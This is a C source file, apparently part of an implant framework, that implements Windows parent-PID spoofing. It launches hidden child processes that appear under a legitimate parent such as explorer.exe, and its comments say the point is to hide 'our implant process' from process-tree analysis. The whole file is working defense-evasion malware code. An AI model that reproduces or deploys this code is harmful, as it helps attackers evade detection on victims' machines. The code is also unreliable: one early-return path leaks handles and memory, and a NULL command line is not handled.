#include "../../include/prism.h"
#include <tlhelp32.h>

// PPID Spoofing
//
// When creating child processes, we spoof the parent PID so process tree
// analysis shows the child under a legitimate parent (e.g., explorer.exe)
// instead of our implant process. Uses PROC_THREAD_ATTRIBUTE_PARENT_PROCESS.

static DWORD find_pid(const char* name) {
    // The build is UNICODE, so Process32First/Next resolve to the W
    // variants. Compare wide process names with _wcsicmp rather than
    // forcing a narrow szExeFile that doesn't actually exist at runtime.
    WCHAR wname[MAX_PATH];
    if (MultiByteToWideChar(CP_ACP, 0, name, -1, wname, MAX_PATH) == 0) return 0;

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe = { sizeof(pe) };
    DWORD pid = 0;
    if (Process32First(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, wname) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return pid;
}

BOOL spoof_create_process(const char* cmdline, const char* parent_name,
                          DWORD creation_flags, PROCESS_INFORMATION* pi) {
    DWORD parent_pid = find_pid(parent_name);
    if (parent_pid == 0) return FALSE;

    HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, parent_pid);
    if (!hParent) return FALSE;

    SIZE_T attr_size = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attr_size);

    LPPROC_THREAD_ATTRIBUTE_LIST attr_list = (LPPROC_THREAD_ATTRIBUTE_LIST)
        HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, attr_size);
    if (!attr_list) { CloseHandle(hParent); return FALSE; }

    if (!InitializeProcThreadAttributeList(attr_list, 1, 0, &attr_size)) {
        HeapFree(GetProcessHeap(), 0, attr_list);
        CloseHandle(hParent);
        return FALSE;
    }

    if (!UpdateProcThreadAttribute(attr_list, 0,
            PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            &hParent, sizeof(HANDLE), NULL, NULL)) {
        DeleteProcThreadAttributeList(attr_list);
        HeapFree(GetProcessHeap(), 0, attr_list);
        CloseHandle(hParent);
        return FALSE;
    }

    STARTUPINFOEXA si = { 0 };
    si.StartupInfo.cb = sizeof(si);
    si.lpAttributeList = attr_list;

    // Fail loudly if the command won't fit — silently truncating would launch
    // a cut-off/invalid command and the caller couldn't tell.
    SIZE_T cmdlen = cmdline ? strlen(cmdline) : 0;
    if (cmdlen >= MAX_PATH) return FALSE;

    char cmd_buf[MAX_PATH];
    strncpy(cmd_buf, cmdline, sizeof(cmd_buf) - 1);
    cmd_buf[sizeof(cmd_buf) - 1] = '\0';

    BOOL result = CreateProcessA(NULL, cmd_buf, NULL, NULL, FALSE,
        creation_flags | EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
        NULL, NULL, &si.StartupInfo, pi);

    DeleteProcThreadAttributeList(attr_list);
    HeapFree(GetProcessHeap(), 0, attr_list);
    CloseHandle(hParent);

    return result;
}
